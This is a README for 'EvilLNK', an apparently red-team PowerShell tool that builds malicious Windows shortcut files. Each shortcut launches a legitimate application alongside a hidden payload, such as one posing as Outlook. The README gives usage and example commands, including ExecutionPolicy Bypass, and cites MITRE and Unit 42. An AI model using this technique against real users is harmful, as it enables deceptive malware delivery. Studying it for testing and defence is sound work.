# EvilLNK

This script generates a malicious shortcut file.
When a target opens the file, both the non-malicious application and the provided payload will get executed.
You may specify a shell (PowerShell or CMD).
The script will default to PowerShell if no option is provided.

## Usage

```ps1
powershell -ExecutionPolicy Bypass
. .\EvilLNK.ps1
Create-EvilLNK
```

Syntax:
```txt
Create-EvilLNK [[-Shell] <String>] [[-Application] <String>] [[-Payload] <String>] [[-OutFile] <String>]
```

## Examples

Create a malicious shortcut file using the default parameters:
```ps1
Create-EvilLNK
```

Create a malicious shortcut file that executes a PowerShell script:
```ps1
Create-EvilLNK -Payload 'powershell -ExecutionPolicy Bypass .\script.ps1'
```

Create a malicious shortcut file that executes a CMD command:
```ps1
Create-EvilLNK CMD -Application 'C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE' -Payload 'echo World > Hello.txt' -OutFile Outlook.lnk
```

For further information see:
```ps1
Get-Help Create-EvilLNK
```

## References

- [[Unit 42] Windows Shortcut (LNK) Malware Strategies](https://unit42.paloaltonetworks.com/lnk-malware/)
- [[MITRE] User Execution: Malicious Link](https://attack.mitre.org/techniques/T1204/001/)
